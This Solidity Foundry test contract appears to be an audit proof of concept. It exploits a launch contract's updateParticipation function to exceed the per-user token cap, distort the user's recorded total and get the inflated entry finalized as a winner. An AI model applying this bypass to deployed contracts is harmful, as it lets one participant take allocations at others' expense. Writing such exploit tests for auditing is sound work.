// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Types.sol";
import "../../src/Launch.sol";
import "forge-std/Test.sol";

contract Exploit_252_L11b1b2_r4 is ExhibitHarness {
    address internal attacker;
    bytes32 internal newParticipationId = keccak256("newParticipation");

    function exploit() internal override {
        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _setupGroup();
        _fundAttacker();
        _doParticipate();
        _doUpdate();
        _finalize();
    }

    function _setupGroup() private {
        _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1e17, isEnabled: true})
        );
    }

    function _fundAttacker() private {
        uint256 amt = 1000 * 10 ** launch.tokenDecimals();
        vm.prank(user1);
        currency.transfer(attacker, amt);
        vm.prank(attacker);
        currency.approve(address(launch), type(uint256).max);
    }

    function _doParticipate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.participate(req, sig);
    }

    function _doUpdate() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 5000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        bool ok = _bypass(
            "exceed maxTokenAmountPerUser via updateParticipation",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req, sig))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(newParticipationId);
        assertEq(info.tokenAmount, 5000 * 10 ** launch.tokenDecimals(), "tokenAmount not set");
        assertGt(info.tokenAmount, 3000 * 10 ** launch.tokenDecimals(), "max not exceeded");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            1400 * 10 ** launch.tokenDecimals(),
            "userTokens not distorted"
        );
    }

    function _finalize() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = newParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
        assertTrue(launch.getParticipationInfo(newParticipationId).isFinalized, "not finalized");
    }
}

